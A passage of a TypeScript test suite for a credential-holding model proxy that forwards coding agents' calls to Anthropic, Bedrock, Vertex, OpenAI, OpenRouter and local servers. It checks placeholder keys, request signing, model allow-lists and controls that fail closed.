import { createVerify, generateKeyPairSync } from "node:crypto";
import { mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { OPENCODE_WATCHER_IGNORE } from "@kado/agents";
import {
  checkEgress,
  type Control,
  type EgressControl,
  type EgressRequest,
} from "@kado/protocol";
import { afterEach, describe, expect, it } from "bun:test";
import { z } from "zod";
import {
  googleAccessToken,
  laptopKeyNames,
  missingModelRoute,
  ModelProxy,
  PROXY_PLACEHOLDER_KEY,
  signV4,
} from "../src";

interface Sent {
  url: string;
  method: string;
  headers: Record<string, string>;
  body: string;
}

/** A stand-in for the model APIs: records what the proxy sent upstream. */
/** The providers in OpenCode's config, as the proxy writes it. */
const OpenCodeProviders = z.object({
  providers: z.record(
    z.string(),
    z.object({
      settings: z.object({ baseURL: z.string(), apiKey: z.string() }),
    }),
  ),
});

const stubFetch = (
  fn: (input: string | URL | Request, init?: RequestInit) => Promise<Response>,
): typeof globalThis.fetch =>
  Object.assign(fn, { preconnect: () => undefined });

const upstream = () => {
  const sent: Array<Sent> = [];
  const fetch = (async (input: string | URL, init?: RequestInit) => {
    const headers: Record<string, string> = {};
    new Headers(init?.headers).forEach((value, key) => {
      headers[key] = value;
    });
    sent.push({
      url: String(input),
      method: init?.method ?? "GET",
      headers,
      body: init?.body ? Buffer.from(init.body as Uint8Array).toString() : "",
    });
    return new Response(JSON.stringify({ ok: true }), {
      status: 200,
      headers: { "content-type": "application/json" },
    });
  }) as typeof globalThis.fetch;
  return { sent, fetch };
};

const proxies: Array<ModelProxy> = [];
const tempDirs: Array<string> = [];

const makeTempAdc = (name: string, contents: string): string => {
  const dir = mkdtempSync(join(tmpdir(), "kado-adc-"));
  tempDirs.push(dir);
  const file = join(dir, name);
  writeFileSync(file, contents, "utf8");
  return file;
};

const vertexAuthReplayFetch = (authHeadersSeen: Array<string>) =>
  stubFetch(async (_url, init) => {
    const auth = new Headers(init?.headers).get("authorization") ?? "";
    authHeadersSeen.push(auth);
    if (auth === "Bearer tok-1") {
      return new Response("unauthorized", { status: 401 });
    }
    return Response.json({ ok: true });
  });

afterEach(async () => {
  for (const p of proxies.splice(0)) await p.close();
  for (const dir of tempDirs.splice(0)) {
    rmSync(dir, { recursive: true, force: true });
  }
});

const started = async (
  upstreams: ConstructorParameters<typeof ModelProxy>[0],
  fetch: typeof globalThis.fetch,
) => {
  const proxy = new ModelProxy(upstreams, { fetch });
  await proxy.start();
  proxies.push(proxy);
  return proxy;
};

const NOT_A_KEY = "anthropic-test-value";

describe("the model proxy", () => {
  it("adds Anthropic's key to model calls, and the agent only ever holds a placeholder", async () => {
    const { sent, fetch } = upstream();
    const proxy = await started({ anthropic: { apiKey: NOT_A_KEY } }, fetch);
    const env = proxy.open("att_1").env("claude");
    expect(env.ANTHROPIC_AUTH_TOKEN).toBe(PROXY_PLACEHOLDER_KEY);
    expect(JSON.stringify(env)).not.toContain(NOT_A_KEY);
    expect(env.ANTHROPIC_BASE_URL).toMatch(
      /^http:\/\/127\.0\.0\.1:\d+\/[0-9a-f]{48}\/anthropic$/,
    );

    const response = await globalThis.fetch(
      `${env.ANTHROPIC_BASE_URL}/v1/messages?beta=true`,
      {
        method: "POST",
        headers: {
          "content-type": "application/json",
          authorization: `Bearer ${PROXY_PLACEHOLDER_KEY}`,
          "x-api-key": "whatever-the-agent-sent",
          "anthropic-version": "2023-06-01",
        },
        body: JSON.stringify({ model: "claude", messages: [] }),
      },
    );
    expect(response.status).toBe(200);
    expect(sent).toHaveLength(1);
    expect(sent[0].url).toBe("https://api.anthropic.com/v1/messages?beta=true");
    expect(sent[0].headers["x-api-key"]).toBe(NOT_A_KEY);
    expect(sent[0].headers.authorization).toBeUndefined();
    expect(sent[0].headers["anthropic-version"]).toBe("2023-06-01");
    expect(JSON.parse(sent[0].body)).toEqual({ model: "claude", messages: [] });
  });

  it("signs Bedrock calls with the worker's AWS credentials", async () => {
    const { sent, fetch } = upstream();
    const proxy = await started(
      {
        bedrock: {
          region: "us-east-1",
          credentials: async () => ({
            accessKeyId: "AKIDFAKEFORTEST",
            secretAccessKey: "not-a-real-secret",
            sessionToken: "session",
          }),
        },
      },
      fetch,
    );
    const env = proxy.open("att_1").env("claude");
    expect(env).toMatchObject({
      CLAUDE_CODE_USE_BEDROCK: "1",
      CLAUDE_CODE_SKIP_BEDROCK_AUTH: "1",
      AWS_REGION: "us-east-1",
    });
    expect(JSON.stringify(env)).not.toContain("AKIDFAKEFORTEST");
    const model = encodeURIComponent("us.anthropic.claude-opus-5-5-v1:0");
    const response = await globalThis.fetch(
      `${env.ANTHROPIC_BEDROCK_BASE_URL}/model/${model}/invoke-with-response-stream`,
      {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: "{}",
      },
    );
    expect(response.status).toBe(200);
    expect(sent[0].url).toBe(
      `https://bedrock-runtime.us-east-1.amazonaws.com/model/${model}/invoke-with-response-stream`,
    );
    expect(sent[0].headers.authorization).toMatch(
      /^AWS4-HMAC-SHA256 Credential=AKIDFAKEFORTEST\/\d{8}\/us-east-1\/bedrock\/aws4_request, SignedHeaders=(accept;)?content-type;host;x-amz-content-sha256;x-amz-date;x-amz-security-token, Signature=[0-9a-f]{64}$/,
    );
    expect(sent[0].headers["x-amz-security-token"]).toBe("session");
  });

  it("points Codex at OpenAI through it, OpenCode's openai provider too, and gives other agents nothing", async () => {
    const { sent, fetch } = upstream();
    const proxy = await started(
      { openai: { apiKey: "openai-test-value" } },
      fetch,
    );
    const grant = proxy.open("att_1");
    const env = grant.env("codex");
    expect(env.OPENAI_API_KEY).toBe(PROXY_PLACEHOLDER_KEY);
    expect(env.CODEX_API_KEY).toBe(PROXY_PLACEHOLDER_KEY);
    await globalThis.fetch(`${env.OPENAI_BASE_URL}/responses`, {
      method: "POST",
      body: "{}",
    });
    expect(sent[0].url).toBe("https://api.openai.com/v1/responses");
    expect(sent[0].headers.authorization).toBe("Bearer openai-test-value");
    expect(
      Object.keys(
        JSON.parse(grant.env("opencode").OPENCODE_CONFIG_CONTENT).providers,
      ),
    ).toEqual(["openai"]);
    expect(grant.env("claude")).toEqual({});
    expect(grant.env("fake")).toEqual({});
  });

  it("gives OpenCode's amazon-bedrock provider the proxy, without credentials, and signs the calls", async () => {
    const { sent, fetch } = upstream();
    const proxy = await started(
      {
        bedrock: {
          region: "us-east-1",
          credentials: async () => ({
            accessKeyId: "AKIDFAKEFORTEST",
            secretAccessKey: NOT_A_KEY,
            sessionToken: "session",
          }),
        },
      },
      fetch,
    );
    const grant = proxy.open("att_1", ["us.amazon.ergo-1.0"]);
    const { OPENCODE_CONFIG_CONTENT } = grant.env(
      "opencode",
      "amazon-bedrock/us.amazon.ergo-1.0",
    );
    expect(OPENCODE_CONFIG_CONTENT).not.toContain("AKIDFAKEFORTEST");
    const parsedConfig = JSON.parse(OPENCODE_CONFIG_CONTENT);
    expect(parsedConfig.agents).toEqual({
      title: { model: "amazon-bedrock/us.amazon.ergo-1.0" },
    });
    expect(
      JSON.parse(grant.env("opencode").OPENCODE_CONFIG_CONTENT),
    ).not.toHaveProperty("agents");
    expect(parsedConfig.lsp).toBe(false);
    expect(parsedConfig.watcher).toEqual({
      ignore: OPENCODE_WATCHER_IGNORE,
    });
    const providers = parsedConfig.providers;
    expect(Object.keys(providers)).toEqual(["amazon-bedrock"]);
    expect(providers["amazon-bedrock"].settings).toEqual({
      baseURL: expect.stringMatching(
        /^http:\/\/127\.0\.0\.1:\d+\/[0-9a-f]+\/bedrock$/,
      ),
      apiKey: PROXY_PLACEHOLDER_KEY,
      region: "us-east-1",
    });
    // OpenCode's Bedrock loader takes a bearer key (apiKey) before it looks
    // at the AWS chain, so the config must carry one and nothing that would
    // send it to the chain: no profile, access keys or session token.
    const settings = providers["amazon-bedrock"].settings;
    expect(settings.apiKey).toBeString();
    expect(settings.region).toBe("us-east-1");
    for (const key of [
      "profile",
      "accessKeyId",
      "secretAccessKey",
      "sessionToken",
    ]) {
      expect(settings).not.toHaveProperty(key);
    }
    const response = await globalThis.fetch(
      `${providers["amazon-bedrock"].settings.baseURL}/model/us.amazon.ergo-1.0/converse-stream`,
      { method: "POST", body: "{}" },
    );
    expect(response.status).toBe(200);
    expect(sent[0].url).toContain(
      "bedrock-runtime.us-east-1.amazonaws.com/model/us.amazon.ergo-1.0/converse-stream",
    );
    expect(sent[0].headers.authorization).toStartWith("AWS4-HMAC-SHA256");
    // A model the run wasn't given is refused.
    const other = await globalThis.fetch(
      `${providers["amazon-bedrock"].settings.baseURL}/model/us.amazon.nova-pro/converse-stream`,
      { method: "POST", body: "{}" },
    );
    expect(other.status).toBe(403);
  });

  it("forwards Gemini to Vertex AI with a token from the worker's identity, and the agent holds only the placeholder", async () => {
    const { sent, fetch } = upstream();
    const MINTED = "ya29.minted-from-worker-identity";
    const proxy = await started(
      {
        vertex: {
          project: "kado-proj",
          location: "us-central1",
          token: async () => MINTED,
        },
      },
      fetch,
    );
    const grant = proxy.open("att_1", ["gemini-2.5-pro"]);
    const { OPENCODE_CONFIG_CONTENT } = grant.env("opencode");
    expect(OPENCODE_CONFIG_CONTENT).not.toContain(MINTED);
    const options = JSON.parse(OPENCODE_CONFIG_CONTENT).providers[
      "google-vertex"
    ].settings;
    expect(options.apiKey).toBe(PROXY_PLACEHOLDER_KEY);
    expect(options.baseURL).toMatch(
      /^http:\/\/127\.0\.0\.1:\d+\/[0-9a-f]+\/vertex\/v1$/,
    );
    const call = (model: string, headers: Record<string, string> = {}) =>
      globalThis.fetch(
        `${options.baseURL}/publishers/google/models/${model}:generateContent`,
        {
          method: "POST",
          headers: {
            "content-type": "application/json",
            authorization: `Bearer ${PROXY_PLACEHOLDER_KEY}`,
            ...headers,
          },
          body: JSON.stringify({ contents: [] }),
        },
      );
    const ok = await call("gemini-2.5-pro");
    expect(ok.status).toBe(200);
    expect(sent).toHaveLength(1);
    expect(sent[0].url).toBe(
      "https://us-central1-aiplatform.googleapis.com/v1/projects/kado-proj/locations/us-central1/publishers/google/models/gemini-2.5-pro:generateContent",
    );
    expect(sent[0].headers.authorization).toBe(`Bearer ${MINTED}`);

    // An unknown model is refused before it reaches Vertex.
    expect((await call("gemini-9-unknown")).status).toBe(403);
    // So is a real-looking token in place of the placeholder.
    const real = await call("gemini-2.5-pro", {
      authorization: "Bearer ya29.a0AfB_realLookingGoogleToken",
    });
    expect(real.status).toBe(401);
    const key = await call("gemini-2.5-pro", {
      "x-goog-api-key": "AIzaSyRealLookingKey",
    });
    expect(key.status).toBe(401);
    expect(sent).toHaveLength(1);
  });

  it("refuses anything that isn't a model call", async () => {
    const { sent, fetch } = upstream();
    const proxy = await started(
      {
        anthropic: { apiKey: NOT_A_KEY },
        bedrock: {
          region: "us-east-1",
          credentials: async () => ({ accessKeyId: "a", secretAccessKey: "b" }),
        },
      },
      fetch,
    );
    const token = new URL(
      proxy.open("att_1").env("claude").ANTHROPIC_BEDROCK_BASE_URL,
    ).pathname.split("/")[1];
    const base = `${proxy.url}/${token}`;
    for (const [method, path] of [
      ["GET", "/anthropic/v1/organizations/me"],
      ["POST", "/anthropic/v1/files"],
      ["GET", "/anthropic/v1/messages"],
      ["POST", "/bedrock/model/x/invoke/extra"],
      ["GET", "/bedrock/foundation-models"],
      ["POST", "/openai/v1/responses"],
      ["POST", "/elsewhere/v1/messages"],
    ]) {
      const response = await globalThis.fetch(`${base}${path}`, {
        method,
        ...(method === "POST" ? { body: "{}" } : {}),
      });
      expect([path, response.status]).toEqual([path, 404]);
    }
    expect(sent).toHaveLength(0);
  });

  it("refuses a model the product's controls deny or hold, and forwards the rest", async () => {
    const { sent, fetch } = upstream();
    const proxy = new ModelProxy(
      { anthropic: { apiKey: NOT_A_KEY } },
      {
        fetch,
        controls: [
          {
            name: "models",
            check: (a) =>
              a.kind !== "model"
                ? { verdict: "allow" }
                : a.subject === "claude-banned"
                  ? { verdict: "deny", reason: "not approved" }
                  : a.subject === "claude-held"
                    ? { verdict: "hold", reason: "needs sign-off" }
                    : { verdict: "allow" },
          },
        ],
      },
    );
    await proxy.start();
    proxies.push(proxy);
    const url = proxy.open("att_1").env("claude").ANTHROPIC_BASE_URL;
    const call = (model: string) =>
      globalThis.fetch(`${url}/v1/messages`, {
        method: "POST",
        body: JSON.stringify({ model, messages: [] }),
      });
    expect((await call("claude-ok")).status).toBe(200);
    const banned = await call("claude-banned");
    expect(banned.status).toBe(403);
    expect(await banned.text()).toContain("models: not approved");
    expect((await call("claude-held")).status).toBe(403);
    expect(sent).toHaveLength(1);
  });

  it("fails closed with 403 when a product control throws", async () => {
    const { sent, fetch } = upstream();
    const entries: Array<{
      message: string;
      data?: Record<string, unknown>;
    }> = [];
    const proxy = new ModelProxy(
      { anthropic: { apiKey: NOT_A_KEY } },
      {
        fetch,
        log: (message, data) => entries.push({ message, data }),
        controls: [
          {
            name: "broken",
            check: () => {
              throw new Error("boom");
            },
          },
        ],
      },
    );
    await proxy.start();
    proxies.push(proxy);
    const url = proxy.open("att_1").env("claude").ANTHROPIC_BASE_URL;
    const response = await globalThis.fetch(`${url}/v1/messages`, {
      method: "POST",
      body: JSON.stringify({ model: "claude-ok", messages: [] }),
    });
    expect(response.status).toBe(403);
    expect(await response.text()).toContain("a control failed: boom");
    expect(sent).toHaveLength(0);
    expect(
      entries.some(
        (e) => e.message === "kado.guard" && e.data?.rule === "product-control",
      ),
    ).toBe(true);
  });

  it("asks controls about a POST whose model is empty, missing or malformed", async () => {
    const { sent, fetch } = upstream();
    const subjects: Array<string> = [];
    const proxy = new ModelProxy(
      { anthropic: { apiKey: NOT_A_KEY } },
      {
        fetch,
        controls: [
          {
            name: "models",
            check: (a) => {
              subjects.push(a.subject);
              return a.subject === ""
                ? { verdict: "deny", reason: "no model named" }
                : { verdict: "allow" };
            },
          },
        ],
      },
    );
    await proxy.start();
    proxies.push(proxy);
    const url = proxy.open("att_1").env("claude").ANTHROPIC_BASE_URL;
    const call = (body: string) =>
      globalThis.fetch(`${url}/v1/messages`, { method: "POST", body });
    for (const body of [
      JSON.stringify({ model: "", messages: [] }),
      JSON.stringify({ messages: [] }),
      "{not json",
    ]) {
      const response = await call(body);
      expect(response.status).toBe(403);
      expect(await response.text()).toContain("models: no model named");
    }
    expect(subjects).toEqual(["", "", ""]);
    expect(sent).toHaveLength(0);
  });

  it("denies a malformed control verdict", async () => {
    const { sent, fetch } = upstream();
    const legacy = {
      name: "legacy",
      check: () => ({ allow: false }),
    } as unknown as Control;
    const proxy = new ModelProxy(
      { anthropic: { apiKey: NOT_A_KEY } },
      { fetch, controls: [legacy] },
    );
    await proxy.start();
    proxies.push(proxy);
    const url = proxy.open("att_1").env("claude").ANTHROPIC_BASE_URL;
    const response = await globalThis.fetch(`${url}/v1/messages`, {
      method: "POST",
      body: JSON.stringify({ model: "claude-ok", messages: [] }),
    });
    expect(response.status).toBe(403);
    expect(await response.text()).toContain("legacy: returned an unexpected");
    expect(sent).toHaveLength(0);
  });

  it("runs the product's controls for a laptop's local model too", async () => {
    const { sent, fetch } = upstream();
    const proxy = new ModelProxy(
      {
        local: {
          baseUrl: "http://host.docker.internal:11434/v1",
          apiKey: "local-test-value",
          api: "openai",
        },
      },
      {
        fetch,
        controls: [
          {
            name: "local-models",
            check: (a) =>
              a.subject === "qwen"
                ? { verdict: "deny", reason: "not this one" }
                : { verdict: "allow" },
          },
        ],
      },
    );
    await proxy.start();
    proxies.push(proxy);
    const url = proxy.open("att_1").localBaseUrl!;
    const call = (model: string) =>
      globalThis.fetch(`${url}/chat/completions`, {
        method: "POST",
        body: JSON.stringify({ model, messages: [] }),
      });
    expect((await call("qwen")).status).toBe(403);
    expect((await call("llama")).status).toBe(200);
    expect(sent).toHaveLength(1);
  });

  it("checks product egressControls before sending credentials upstream and fails closed on deny, throw, or malformed verdict", async () => {
    const seen: Array<EgressRequest> = [];
    const logged: Array<{ message: string; data?: Record<string, unknown> }> =
      [];
    const { sent, fetch } = upstream();
    const proxy = new ModelProxy(
      { anthropic: { apiKey: NOT_A_KEY } },
      {
        fetch,
        protectedData: true,
        log: (message, data) => logged.push({ message, data }),
        egressControls: [
          {
            name: "host-policy",
            check: (req) => {
              seen.push(req);
              if (req.owner === "blocked") {
                return { allow: false, reason: "org egress disabled" };
              }
              if (req.owner === "throw") {
                throw new Error("policy down");
              }
              if (req.owner === "malformed") {
                return JSON.parse('{"ok":true}');
              }
              return { allow: true };
            },
          } satisfies EgressControl,
        ],
      },
    );
    await proxy.start();
    proxies.push(proxy);

    const callAs = (owner: string) =>
      globalThis.fetch(
        `${proxy.open(`att_${owner}`, undefined, { owner }).env("claude").ANTHROPIC_BASE_URL}/v1/messages`,
        {
          method: "POST",
          body: JSON.stringify({ model: "claude-ok", messages: [] }),
        },
      );

    expect((await callAs("acme")).status).toBe(200);
    expect(seen[0]).toEqual({
      owner: "acme",
      host: "api.anthropic.com",
      purpose: "model",
      protectedData: true,
    });
    expect(sent).toHaveLength(1);

    const denied = await callAs("blocked");
    expect(denied.status).toBe(403);
    expect(await denied.text()).toContain("host-policy: org egress disabled");

    const thrown = await callAs("throw");
    expect(thrown.status).toBe(403);
    expect(await thrown.text()).toContain(
      "an egress control failed: policy down",
    );

    const malformed = await callAs("malformed");
    expect(malformed.status).toBe(403);
    expect(await malformed.text()).toContain("returned an unexpected verdict");

    expect(sent).toHaveLength(1);
    expect(
      logged.filter(
        (e) => e.message === "kado.guard" && e.data?.rule === "egress-control",
      ),
    ).toHaveLength(3);
  });

  it("checks resolved hostnames across all 6 upstreams and honors per-grant protectedData overrides", async () => {
    const seen: Array<EgressRequest> = [];
    let credsMinted = 0;
    let tokensMinted = 0;
    const { sent, fetch } = upstream();
    const proxy = new ModelProxy(
      {
        bedrock: {
          region: "us-east-1",
          credentials: async () => {
            credsMinted++;
            return { accessKeyId: "AKID", secretAccessKey: "SEC" };
          },
        },
        vertex: {
          project: "p",
          location: "us",
          token: async () => {
            tokensMinted++;
            return "tok";
          },
        },
        anthropic: { apiKey: NOT_A_KEY, baseUrl: "https://anth.custom.test" },
        openai: { apiKey: "oai-test" },
        openrouter: { apiKey: "or-test" },
        local: {
          baseUrl: "http://host.docker.internal:11434/v1",
          apiKey: "loc-test",
          api: "openai",
        },
      },
      {
        fetch,
        egressControls: [
          {
            name: "record",
            check: (req) => {
              seen.push(req);
              if (req.owner === "deny-creds") {
                return { allow: false, reason: "blocked before mint" };
              }
              return { allow: true };
            },
          },
        ],
      },
    );
    await proxy.start();
    proxies.push(proxy);

    const open = (owner?: string, protectedData?: boolean) =>
      proxy.open("att_all", undefined, { owner, protectedData });
    const g = open("acme", true);
    const oc = JSON.parse(g.env("opencode").OPENCODE_CONFIG_CONTENT).providers;

    await globalThis.fetch(
      `${oc["amazon-bedrock"].settings.baseURL}/model/m/converse`,
      { method: "POST", body: "{}" },
    );
    await globalThis.fetch(
      `${oc["google-vertex"].settings.baseURL}/publishers/google/models/gemini-2.5-pro:generateContent`,
      { method: "POST", body: JSON.stringify({ contents: [] }) },
    );
    await globalThis.fetch(`${oc.anthropic.settings.baseURL}/messages`, {
      method: "POST",
      body: JSON.stringify({ model: "c", messages: [] }),
    });
    await globalThis.fetch(`${oc.openai.settings.baseURL}/responses`, {
      method: "POST",
      body: JSON.stringify({ model: "g", input: [] }),
    });
    await globalThis.fetch(
      `${oc.openrouter.settings.baseURL}/chat/completions`,
      {
        method: "POST",
        body: JSON.stringify({ model: "a/b", messages: [] }),
      },
    );
    await globalThis.fetch(`${g.localBaseUrl}/chat/completions`, {
      method: "POST",
      body: JSON.stringify({ model: "qwen", messages: [] }),
    });

    expect(seen.map((r) => [r.owner, r.host, r.protectedData])).toEqual([
      ["acme", "bedrock-runtime.us-east-1.amazonaws.com", true],
      ["acme", "aiplatform.us.rep.googleapis.com", true],
      ["acme", "anth.custom.test", true],
      ["acme", "api.openai.com", true],
      ["acme", "openrouter.ai", true],
      ["acme", "host.docker.internal", true],
    ]);
    expect(sent).toHaveLength(6);

    const credsBefore = credsMinted;
    const tokensBefore = tokensMinted;
    const deniedGrant = open("deny-creds");
    const deniedOc = JSON.parse(
      deniedGrant.env("opencode").OPENCODE_CONFIG_CONTENT,
    ).providers;
    expect(
      (
        await globalThis.fetch(
          `${deniedOc["amazon-bedrock"].settings.baseURL}/model/m/converse`,
          { method: "POST", body: "{}" },
        )
      ).status,
    ).toBe(403);
    expect(
      (
        await globalThis.fetch(
          `${deniedOc["google-vertex"].settings.baseURL}/publishers/google/models/gemini-2.5-pro:generateContent`,
          { method: "POST", body: JSON.stringify({ contents: [] }) },
        )
      ).status,
    ).toBe(403);
    expect(credsMinted).toBe(credsBefore);
    expect(tokensMinted).toBe(tokensBefore);
    expect(seen.at(-1)?.protectedData).toBe(false);
  });

  it("short-circuits checkEgress on first refusal and supplies default reason when omitted", async () => {
    const called: Array<string> = [];
    const req: EgressRequest = {
      owner: "acme",
      host: "api.anthropic.com",
      purpose: "model",
      protectedData: false,
    };
    const verdict = await checkEgress(
      [
        {
          name: "first-allow",
          check: () => {
            called.push("first-allow");
            return { allow: true };
          },
        },
        {
          name: "no-reason",
          check: () => {
            called.push("no-reason");
            return JSON.parse('{"allow":false}');
          },
        },
        {
          name: "never-called",
          check: () => {
            called.push("never-called");
            return { allow: true };
          },
        },
      ],
      req,
    );
    expect(verdict).toEqual({
      allow: false,
      reason: "no-reason: no reason given",
    });
    expect(called).toEqual(["first-allow", "no-reason"]);
  });

  it("works only for its own run, and stops when the run ends", async () => {
    const { sent, fetch } = upstream();
    const proxy = await started({ anthropic: { apiKey: NOT_A_KEY } }, fetch);
    const mine = proxy.open("att_1");
    const theirs = proxy.open("att_2");
    const mineUrl = mine.env("claude").ANTHROPIC_BASE_URL;
    expect(theirs.env("claude").ANTHROPIC_BASE_URL).not.toBe(mineUrl);
    const call = (url: string) =>
      globalThis.fetch(`${url}/v1/messages`, { method: "POST", body: "{}" });

    expect((await call(`${proxy.url}/not-a-run/anthropic`)).status).toBe(403);
    expect((await call(mineUrl)).status).toBe(200);
    mine.close();
    expect((await call(mineUrl)).status).toBe(403);
    expect((await call(theirs.env("claude").ANTHROPIC_BASE_URL)).status).toBe(
      200,
    );
    expect(sent).toHaveLength(2);
  });

  it("forwards only the run's own models, when it knows them", async () => {
    const { sent, fetch } = upstream();
    const proxy = await started({ anthropic: { apiKey: NOT_A_KEY } }, fetch);
    const url = proxy
      .open("att_1", ["claude-sonnet-4-5[1m]", "claude-haiku-4-5"])
      .env("claude").ANTHROPIC_BASE_URL;
    const call = (body: unknown) =>
      globalThis.fetch(`${url}/v1/messages`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify(body),
      });
    expect((await call({ model: "claude-sonnet-4-5" })).status).toBe(200);
    expect((await call({ model: "claude-haiku-4-5" })).status).toBe(200);
    const refused = await call({ model: "claude-opus-5-5" });
    expect(refused.status).toBe(403);
    expect(await refused.text()).toContain("claude-opus-5-5");
    // A body naming no model isn't a way around it.
    expect((await call({ messages: [] })).status).toBe(403);
    expect(sent).toHaveLength(2);
    // Without a list, any model goes, as before.
    const open = proxy.open("att_2").env("claude").ANTHROPIC_BASE_URL;
    const any = await globalThis.fetch(`${open}/v1/messages`, {
      method: "POST",
      body: JSON.stringify({ model: "claude-opus-5-5" }),
    });
    expect(any.status).toBe(200);
  });

  it("checks Bedrock's model in the path", async () => {
    const { sent, fetch } = upstream();
    const proxy = await started(
      {
        bedrock: {
          region: "us-east-1",
          credentials: async () => ({
            accessKeyId: "AKIDFAKEFORTEST",
            secretAccessKey: "not-a-real-secret",
          }),
        },
      },
      fetch,
    );
    const base = proxy
      .open("att_1", ["us.anthropic.claude-sonnet-4-5-v1:0"])
      .env("claude").ANTHROPIC_BEDROCK_BASE_URL;
    const call = (model: string) =>
      globalThis.fetch(
        `${base}/model/${encodeURIComponent(model)}/invoke-with-response-stream`,
        { method: "POST", body: "{}" },
      );
    expect((await call("us.anthropic.claude-sonnet-4-5-v1:0")).status).toBe(
      200,
    );
    expect((await call("us.anthropic.claude-opus-5-5-v1:0")).status).toBe(403);
    expect(sent).toHaveLength(1);
  });

  it("signs a request the way the AWS SDK does", () => {
    const headers = signV4({
      method: "POST",
      url: new URL(
        "https://bedrock-runtime.us-east-1.amazonaws.com/model/us.anthropic.claude-opus-5-5-v1%3A0/invoke-with-response-stream",
      ),
      headers: {
        "content-type": "application/json",
        accept: "application/vnd.amazon.eventstream",
        "x-amzn-bedrock-trace": "ENABLED",
      },
      body: Buffer.from(
        JSON.stringify({
          anthropic_version: "bedrock-2023-05-31",
          messages: [],
        }),
      ),
      credentials: {
        accessKeyId: "AKIDFAKEFORTEST",
        secretAccessKey: "not-a-real-secret",
        sessionToken: "session-xyz",
      },
      region: "us-east-1",
      service: "bedrock",
      now: new Date("2026-11-16T12:34:56Z"),
    });
    // What @smithy/signature-v4 gives for the same request.
    expect(headers.authorization).toBe(
      "AWS4-HMAC-SHA256 Credential=AKIDFAKEFORTEST/20261116/us-east-1/bedrock/aws4_request, SignedHeaders=accept;content-type;host;x-amz-content-sha256;x-amz-date;x-amz-security-token;x-amzn-bedrock-trace, Signature=b27d2c7433f284ec71c183cf4754a0f253401e7d2c350d8ba6fefbcf89fe68f5",
    );
  });
});

describe("the model proxy behind an egress proxy", () => {
  it("names the egress proxy on Anthropic's calls, and sends Bedrock's to its VPC endpoint", async () => {
    const seen: Array<[string, unknown]> = [];
    const fetch = (async (input: string | URL, init?: RequestInit) => {
      seen.push([
        new URL(String(input)).host,
        (init as { proxy?: string } | undefined)?.proxy,
      ]);
      return new Response("{}", { status: 200 });
    }) as typeof globalThis.fetch;
    const proxy = new ModelProxy(
      {
        anthropic: { apiKey: NOT_A_KEY },
        bedrock: {
          region: "us-east-1",
          credentials: async () => ({
            accessKeyId: "AKIDFAKEFORTEST",
            secretAccessKey: "not-a-secret",
          }),
        },
      },
      { fetch, proxy: "http://pool-acme:pw@proxy.internal:3128" },
    );
    await proxy.start();
    proxies.push(proxy);
    // Claude takes Bedrock here; Anthropic's route sits beside it.
    const bedrock = proxy
      .open("att_p")
      .env("claude").ANTHROPIC_BEDROCK_BASE_URL;
    const anthropic = bedrock.replace(/\/bedrock$/, "/anthropic");
    await globalThis.fetch(`${anthropic}/v1/messages`, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: "{}",
    });
    await globalThis.fetch(`${bedrock}/model/m/invoke`, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: "{}",
    });
    expect(seen).toEqual([
      ["api.anthropic.com", "http://pool-acme:pw@proxy.internal:3128"],
      ["bedrock-runtime.us-east-1.amazonaws.com", undefined],
    ]);
  });
});

describe("the model proxy's other providers", () => {
  it("carries OpenCode's OpenRouter models with Kado's key, and only the run's model", async () => {
    const { sent, fetch } = upstream();
    const proxy = await started(
      {
        openrouter: { apiKey: "openrouter-test-value" },
        anthropic: { apiKey: NOT_A_KEY },
      },
      fetch,
    );
    const grant = proxy.open("att_1", ["anthropic/claude-x"]);
    const env = grant.env("opencode");
    expect(JSON.stringify(env)).not.toContain("openrouter-test-value");
    expect(JSON.stringify(env)).not.toContain(NOT_A_KEY);
    const config = OpenCodeProviders.parse(
      JSON.parse(env.OPENCODE_CONFIG_CONTENT),
    );
    expect(Object.keys(config.providers).sort()).toEqual([
      "anthropic",
      "openrouter",
    ]);
    expect(config.providers.openrouter.settings.apiKey).toBe(
      PROXY_PLACEHOLDER_KEY,
    );
    const call = (model: string) =>
      globalThis.fetch(
        `${config.providers.openrouter.settings.baseURL}/chat/completions`,
        {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({ model, messages: [] }),
        },
      );
    expect((await call("anthropic/claude-x")).status).toBe(200);
    expect(sent[0].url).toBe("https://openrouter.ai/api/v1/chat/completions");
    expect(sent[0].headers.authorization).toBe("Bearer openrouter-test-value");
    expect((await call("openai/gpt-x")).status).toBe(403);
    expect(sent).toHaveLength(1);
  });

  it("holds a laptop's local server key, and the agent gets the proxy's URL", async () => {
    const { sent, fetch } = upstream();
    const proxy = await started(
      {
        local: {
          baseUrl: "http://host.docker.internal:11434/v1",
          apiKey: "local-test-value",
          api: "openai",
        },
      },
      fetch,
    );
    const grant = proxy.open("att_1", ["something-else"]);
    expect(grant.localBaseUrl).toMatch(/\/local\/v1$/);
    const response = await globalThis.fetch(
      `${grant.localBaseUrl}/chat/completions`,
      {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ model: "qwen", messages: [] }),
      },
    );
    // The person's own server serves the model they set up.
    expect(response.status).toBe(200);
    expect(sent[0].url).toBe(
      "http://host.docker.internal:11434/v1/chat/completions",
    );
    expect(sent[0].headers.authorization).toBe("Bearer local-test-value");
  });

  it("does not forward a local model key through a redirect", async () => {
    const paths: string[] = [];
    const server = Bun.serve({
      hostname: "127.0.0.1",
      port: 0,
      fetch(request) {
        const url = new URL(request.url);
        paths.push(url.pathname);
        return url.pathname === "/v1/chat/completions"
          ? Response.redirect(new URL("/other", url).href, 307)
          : Response.json({ ok: true });
      },
    });
    try {
      const proxy = await started(
        {
          local: {
            baseUrl: server.url.origin + "/v1",
            apiKey: "local-test-value",
            api: "openai",
          },
        },
        globalThis.fetch,
      );
      const grant = proxy.open("att_1");
      const response = await globalThis.fetch(
        `${grant.localBaseUrl}/chat/completions`,
        {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({ model: "qwen", messages: [] }),
        },
      );
      expect(paths).toEqual(["/v1/chat/completions"]);
      expect(response.status).toBe(502);
    } finally {
      await server.stop(true);
    }
  });

  it("names the missing route before a run starts", () => {
    expect(missingModelRoute(["bedrock"], "claude", undefined)).toBeUndefined();
